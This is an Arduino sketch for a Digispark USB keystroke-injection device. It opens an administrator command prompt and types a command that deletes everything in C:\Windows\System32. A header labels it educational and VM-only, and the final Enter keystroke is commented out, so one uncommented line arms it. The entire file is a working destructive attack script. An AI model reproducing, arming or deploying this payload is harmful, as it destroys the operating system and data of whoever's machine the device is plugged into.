#include "DigiKeyboard.h"

// ============================================================
// ⚠️ DESTRUCTIVE PAYLOAD — EDUCATIONAL USE ONLY — VM ONLY
//    Types a System32 delete command in an ADMIN cmd window.
//    The final Enter is COMMENTED — uncomment to execute.
//    UAC prompt must still be confirmed manually.
//    Requires English (US) keyboard layout.
// ============================================================

// Type string slowly — print() drops chars on long commands!
void typeStr(const char* s) {
  for (const char* p = s; *p; p++) {
    DigiKeyboard.write((uint8_t)*p);
    DigiKeyboard.delay(30);
  }
}

bool done = false;

void setup() {
}

void loop() {
  if (!done) {
    DigiKeyboard.delay(2000);

    // 1) Win + R
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
    DigiKeyboard.delay(1000);

    // 2) Type "cmd"
    typeStr("cmd");
    DigiKeyboard.delay(500);

    // 3) Ctrl + Shift + Enter => run as administrator
    DigiKeyboard.sendKeyStroke(KEY_ENTER, MOD_CONTROL_LEFT | MOD_SHIFT_LEFT);
    DigiKeyboard.delay(3500);   // UAC must be confirmed manually

    // 4) Type the delete command (NOT executed — Enter is commented)
    typeStr("del /f /s /q /a C:\\Windows\\System32\\*.*");
    DigiKeyboard.delay(500);

    // ⛔ TO EXECUTE: uncomment the line below (this Enter runs the command!)
    // DigiKeyboard.sendKeyStroke(KEY_ENTER);

    done = true;
  }
  DigiKeyboard.delay(1000);
}
